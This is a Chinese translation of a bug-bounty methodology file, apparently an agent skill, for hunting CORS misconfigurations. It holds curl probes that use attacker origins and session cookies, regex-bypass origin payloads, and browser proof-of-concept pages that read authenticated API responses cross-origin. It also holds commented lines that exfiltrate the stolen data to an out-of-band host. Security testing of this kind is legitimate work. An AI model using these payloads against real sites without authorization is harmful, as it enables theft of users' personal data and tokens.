---
name: hunt-cors
description: "Hunt CORS Misconfiguration — origin-reflection with credentials, null-origin trust, subdomain-regex bypass (unanchored vs unescaped-dot vs prefix-only), pre-flight (OPTIONS) gating bypass, postMessage origin checks. High only when an attacker-controlled origin can perform a CREDENTIALED cross-origin read of sensitive data and you have proven it in a browser. Use when testing API endpoints, SPAs, or any app emitting Access-Control-* headers."
report_count: 7
sources: hackerone_public
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-cors/SKILL.md](../../../../skills/hunt-cors/SKILL.md)

# HUNT-CORS —— 跨源资源共享（CORS）配置错误

## 真正能拿钱的情况（以及拿不到的情况）

CORS 只有在攻击者控制的源能够对敏感的已认证数据执行**带凭证的**
跨源读取，并且你有浏览器 PoC 证明响应体可以从 `evil.com` 读取时，
才值 High。

两条浏览器硬性规则会毙掉大多数所谓“发现项” —— 先检查这些：

- **`Access-Control-Allow-Origin: *` 不能与凭证一起使用。**
  如果服务器返回 `ACAO: *`，浏览器会拒绝为带 `credentials: include` 的请求
  发送/暴露响应。仅有通配符的端点是**不能**做凭证利用的。只有当它提供的
  数据在*没有*会话的情况下也敏感时才有意思（罕见） —— 通常属于
  Informational/Low。
- **`Access-Control-Allow-Credentials: true` 单独存在毫无意义。** 它
  仅当 `ACAO` 反射/允许你的特定攻击者源，且跨源带凭证的 `fetch` 确实返回
  可读的响应体时才有意义。在一个不反射你的源的响应上出现 ACAC
  什么都证明不了。

如果你无法在真实浏览器中演示一个可读的跨源已认证响应体，你就没有 High。
不要只提交 header diff。

---

## 皇冠明珠目标

- **反射任意源 + 凭证** —— 服务器回显 `Origin` 头并且
  设置 `ACAC: true` → 任何站点都能读取已认证的 API 响应。经典 High。
- **信任 null 源** —— `ACAO: null` + `ACAC: true`。一个 `sandbox` iframe（或
  `data:`/重定向链）会发出 `Origin: null`，于是任何页面都能读取已认证数据。
- **子域正则绕过** —— 带解析缺陷的可信源正则。正确的 payload 取决于
  *哪一种*缺陷（见 Phase 3 —— 大多数技能就是在这里搞错的）。
- **子域接管 → 可信源** —— 一个被 CORS 策略信任的悬空子域；
  接管它，把 PoC 托管在那里（见 hunt-subdomain）。
- **postMessage 缺失/宽松的源检查** —— 处理
  `event.data` 而不严格校验 `event.origin` 的处理器。

---

## 攻击面信号

```
Any endpoint returning an Access-Control-Allow-Origin header
API endpoints:   /api/*, /v1/*, /graphql
Profile/account: /api/me, /api/profile, /api/user, /api/session
Secrets/tokens:  /api/tokens, /api/keys, /api/csrf, /api/account/settings
Financial:       /api/balance, /api/transactions
Admin/internal:  /api/admin/*, /api/internal/*
```

优先关注满足以下条件的端点：(a) 需要会话 cookie，且 (b) 在响应体中返回 PII、
令牌、CSRF 令牌或其他机密。

---

## 逐步挖掘方法论

### Phase 1 —— 发现 CORS 端点

```bash
# Probe API endpoints. Use GET (not -I): some servers only emit CORS on GET,
# and -I sends HEAD which may be handled differently.
while read url; do
  result=$(curl -s -D - -o /dev/null "$url" \
    -H "Origin: https://evil.com" \
    -H "Cookie: $SESSION_COOKIE" | grep -i "access-control")
  [ -n "$result" ] && echo "=== $url ===" && echo "$result"
done < recon/$TARGET/api-endpoints.txt

# httpx bulk check
cat recon/$TARGET/live-hosts.txt | awk '{print $1}' | \
  httpx -H "Origin: https://evil.com" -match-string "access-control-allow-origin"
```

### Phase 2 —— 反射任意源 + null 源

```bash
# Does the server reflect an arbitrary Origin back?
curl -s -D - -o /dev/null https://$TARGET/api/me \
  -H "Origin: https://evil.com" \
  -H "Cookie: $SESSION_COOKIE" | grep -i "access-control"

# Vulnerable (the High case):
#   Access-Control-Allow-Origin: https://evil.com   <- reflects attacker origin
#   Access-Control-Allow-Credentials: true          <- + credentials => readable
#
# NOT exploitable for credentialed theft:
#   Access-Control-Allow-Origin: *                   <- browser blocks creds read
#   (no ACAC, or ACAC absent)                        <- not credentialed

# Null-origin trust
curl -s -D - -o /dev/null https://$TARGET/api/me \
  -H "Origin: null" \
  -H "Cookie: $SESSION_COOKIE" | grep -i "access-control"
# Looking for:  Access-Control-Allow-Origin: null  +  ACAC: true
```

### Phase 3 —— 子域 / 可信源正则绕过

正确的 payload 取决于服务器存在**哪一种**正则缺陷。先识别
类别，再发送匹配的 payload。搞错会浪费这次测试，
并产生假阴性。

| 服务器正则（意图：信任 `*.target.com`）                                     | 缺陷                                     | 可匹配的绕过源                                                                       | 原因                                                                                                                      |
| --------------------------------------------------------------------------- | ---------------------------------------- | ------------------------------------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------- |
| `^https?://.*\.target\.com$`                                                | **无** —— 转义点 + 结尾锚定。正确。      | （没有简单绕过）                                                                     | `evil.target.com` 按设计就在范围内；`x.target.com.evil.com` 以 `.evil.com` 结尾，无法通过 `$`。继续换目标或寻找子域接管。 |
| `^https?://.*target\.com$`                                                  | **缺少点分隔符**（`target` 前没有 `\.`） | `https://eviltarget.com`                                                             | `.*target\.com$` 匹配 `eviltarget.com` —— 攻击者注册 `eviltarget.com`。                                                   |
| `^https?://.*\.target\.com`                                                 | **缺少结尾锚定 `$`**                     | `https://x.target.com.evil.com`                                                      | 正则匹配的是前缀；`.target.com` 出现之后，`.evil.com` 被忽略（没有 `$`）。                                                |
| `^https?://target\.com`                                                     | **仅前缀，没有 `$`**                     | `https://target.com.evil.com`                                                        | 匹配 `target.com` 前缀；其余部分不受约束。                                                                                |
| `^https?://.*\.target\.com$` 但正则中的点是**未转义**的（`.*.target.com$`） | **未转义的点** = “任意字符”              | `https://xtargetXcom...` 形式，或 `https://evilZtargetZcom`，其中 `Z` 为任意单个字符 | `.` 匹配任意字符，扩大了匹配范围。                                                                                        |
| 以上任意一种                                                                | **浏览器在 Origin 中发送的特殊字符**     | `https://target.com%60.evil.com`、`https://target.com\x60evil.com`                   | 某些解析器会把反引号/下划线当作字母；Safari/较旧的浏览器可能发出不寻常的源。确认浏览器确实发送了它。                      |

```bash
# Send each class-specific payload and watch what the server reflects.
for ORIGIN in \
  "https://evil.target.com" \
  "https://eviltarget.com" \
  "https://x.target.com.evil.com" \
  "https://target.com.evil.com" \
  "https://target.com%60.evil.com" \
  "http://target.com"; do
  RESULT=$(curl -s -D - -o /dev/null "https://$TARGET/api/me" \
    -H "Origin: $ORIGIN" \
    -H "Cookie: $SESSION_COOKIE" | grep -i "access-control")
  echo "[$ORIGIN] -> ${RESULT:-no CORS}"
done
```

只有当服务器把你**可注册的源**反射进 `ACAO` 且带 `ACAC: true` 时，
绕过才是真的。`evil.target.com` 被反射回来不是漏洞，除非
你确实能控制一个 `*.target.com` 主机（那就见 Phase 6 / hunt-subdomain）。

### Phase 3b —— 信任不安全的（HTTP）源

如果 ACAO 在 ACAC:true 的情况下反射/允许任何 `http://` 源（即使是一个正确锚定、在范围内的源），
那么处于该明文主机网络路径上的攻击者可以注入一个页面，读取已认证的跨源响应体 ——
不需要正则缺陷，明文 scheme 本身**就是**缺陷。

```bash
curl -s -D- -o/dev/null "https://$TARGET/api/me" -H "Origin: http://sub.$TARGET" -H "Cookie: $SESSION" | grep -i access-control
```

只有 MITM 能够占据那个 http 源（没有 HSTS 预加载）时才成立。与 `hunt-tls-network` 搭配使用。
（PortSwigger：CORS with trusted insecure protocols。）

### Phase 4 —— 预检（OPTIONS）门控绕过

非简单请求（自定义头、`PUT`/`DELETE`/`PATCH`、非简单
`Content-Type`）会触发 CORS **预检** `OPTIONS`。浏览器只有在预检响应
授权了该方法/头时，才会发送真实请求。要测两件事：

1. **预检是否为你的源授权任意方法/头？**
   如果 `Access-Control-Allow-Methods` / `Access-Control-Allow-Headers` 反射
   你的任意请求，恶意源就能驱动改变状态的请求
   （关联到本会被 JSON/SameSite 阻止的写入）。

```bash
curl -s -D - -o /dev/null -X OPTIONS "https://$TARGET/api/account/email" \
  -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: PUT" \
  -H "Access-Control-Request-Headers: x-custom-auth, content-type" \
  | grep -i "access-control"
# Vulnerable: ACAO reflects evil.com + ACAC:true +
#   Access-Control-Allow-Methods: PUT  +  Access-Control-Allow-Headers: x-custom-auth
# => attacker origin can issue authed PUT/DELETE with custom headers.
```

2. **预检在服务端真的被执行了吗？** 有些服务器在 `OPTIONS` 上反射
   源，但实际的 GET/POST 也会反射 —— 读路径才是
   漏洞；预检只是确认写路径可达。也要直接测试
   GET/POST —— 永远不要假设预检结果等同于真实请求的
   结果。在浏览器中确认，因为 curl 完全忽略 CORS。

### Phase 5 —— 浏览器 PoC（唯一能证明影响的东西）

curl **不**执行 CORS —— 即使在浏览器会阻止读取的情况下，它也会
开开心心地把反射的头显示给你看。**每个 CORS High 都需要浏览器 PoC。**

**5a. 反射任意源读取**（托管在 evil.com，在已登录目标的情况下打开）：

```html
<!doctype html><body><pre id="out"></pre>
<script>
fetch("https://TARGET/api/me", {credentials: "include"})
  .then(r => r.text())
  .then(d => {
    document.getElementById("out").innerText = d;        // prove readable body
    // OOB proof: fetch("https://OOB-ID.oastify.com/?d="+encodeURIComponent(d));
  })
  .catch(e => document.getElementById("out").innerText = "BLOCKED: " + e);
</script></body>
```

如果你看到 `BLOCKED` / 一个 TypeError，浏览器拒绝了该读取 —— 无论 curl
显示了什么，它都**不是**有效发现项（这就是 `ACAO: *` + creds 的情况）。

**5b. null 源读取** —— 一个 `sandbox` iframe 发送 `Origin: null`。内部
文档必须缺少 `allow-same-origin`，这样它的源才是不透明的（`null`）：

```html
<!doctype html><body>
<!-- Outer page hosted anywhere -->
<iframe sandbox="allow-scripts" srcdoc='
  <script>
    fetch("https://TARGET/api/me", {credentials: "include"})
      .then(r => r.text())
      .then(d => parent.postMessage(d, "*"));
  &lt;/script&gt;'></iframe>
<script>
window.addEventListener("message", e => {
  // d is the authed body, read cross-origin via a null Origin
  // fetch("https://OOB-ID.oastify.com/?d="+encodeURIComponent(e.data));
  console.log("NULL-ORIGIN READ:", e.data);
});
</script></body>
```

（其他 null 源发出者：`data:` / `blob:` 文档，或者把
请求经过一个 302 重定向链弹跳，其最后一跳是跨 scheme 的。）

**5c. 可信子域读取** —— 一旦你控制了一个被正则信任的主机
（通过接管获得的真实子域，或匹配 Phase 3 中某个有缺陷正则的可注册源），
把 **5a** 托管在那里。被反射的源现在就是你合法提供的源，
于是浏览器允许该读取。

### Phase 6 —— postMessage 源检查

```bash
# Find message handlers that don't strictly validate event.origin.
grep -rEn "addEventListener\(['\"]message" recon/$TARGET/ --include="*.js" \
  | grep -v "\.origin"
# Then audit each hit: does it check event.origin against an allowlist
# BEFORE using event.data? Weak checks to flag:
#   .indexOf("target.com") > -1      <- "target.com.evil.com" passes
#   .endsWith("target.com")          <- "eviltarget.com" passes
#   startsWith("https://target")     <- "https://target.evil.com" passes
#   no check at all
```

postMessage 是与 HTTP CORS 不同的类别 —— 影响在 DOM 侧（XSS、
客户端认证绕过）。利用深度见 hunt-dom。

---

## 自动化（仅用于研判 —— 绝不是证据）

```bash
# corsy — fast reflection/null/pre-domain checks
pip3 install corsy
corsy -u https://$TARGET -t 10 --headers "Cookie: $SESSION_COOKIE"

# nuclei CORS templates
nuclei -u https://$TARGET -t http/misconfiguration/cors/

# Burp: passively flags origin reflection; always re-confirm in a real browser.
```

每个自动化命中都只是线索，不是发现项。在浏览器中复现 5a/5b。

---

## 利用链表

| CORS 发现项               | 关联到                                           | 影响                                    |
| ------------------------- | ------------------------------------------------ | --------------------------------------- |
| 反射攻击者源 + 凭证       | 浏览器读取 `/api/me`、`/api/tokens`、`/api/csrf` | PII + 令牌 + CSRF 令牌窃取 → 常导致 ATO |
| 反射源 + 读取 CSRF 令牌   | hunt-csrf：窃取令牌 → 伪造状态变更               | 针对受 CSRF 保护表单的 CSRF             |
| 预检允许任意方法/头       | 从恶意源驱动已认证的 `PUT`/`DELETE`              | 跨源状态变更                            |
| 可信子域存在 XSS          | hunt-xss → 从可信源执行 5a                       | 可靠的带凭证读取                        |
| 悬空的可信子域            | hunt-subdomain 接管 → 在那里托管 5c              | 完整的带凭证读取                        |
| postMessage 无/宽松源检查 | hunt-dom：注入 iframe，发送构造的消息            | DOM XSS / 客户端认证绕过                |

---

## 验证纪律（提交前阅读）

- **浏览器证据是强制的。** curl 反射一个头**不是**利用。
  展示从 `evil.com` 读取已认证响应体的截图/控制台日志。如果
  fetch 抛出异常 / 记录 `BLOCKED`，你什么都没有。
- **`ACAO: *` + 凭证 = 不是发现项。** 浏览器会阻止它。只有当数据是
  未认证也敏感时（那通常是 Low）才去追通配符。
- **`ACAC: true` 单独什么都证明不了** —— 它必须与你的反射源
  以及一次成功可读的跨源响应体配对。
- **把正则类别与 payload 匹配（Phase 3）。** 不要对
  结尾锚定且点已转义的正则提交 `target.com.evil.com` —— 它不
  匹配，也不是漏洞。
- **`evil.target.com` 被反射不自动等于漏洞** —— 它按设计就是
  范围内的子域，除非你确实能控制它。
- **OOB 确认**用于盲打/无头场景：把读到的响应体外泄到
  Burp Collaborator / oastify 主机并展示交互。使用每次测试唯一的
  标记，确保命中明确属于你。
- **敏感数据要求。** 可读的 `/api/health` 不是 High。把读取
  关联到 PII、令牌、机密或财务数据，以支撑严重等级。

**严重性：**

- 反射攻击者源 + 凭证 + 敏感响应体，浏览器已证明：High
- 预检为攻击者源授权敏感操作的状态变更：High
- null 源 + 敏感已认证响应体，浏览器已证明：Medium–High
- 子域接管/XSS 辅助的带凭证读取：High/Critical
- 反射源，但无凭证 / 非敏感：Low–Informational
- 仅 `ACAO: *`（不可能带凭证）：Informational，除非数据是机密
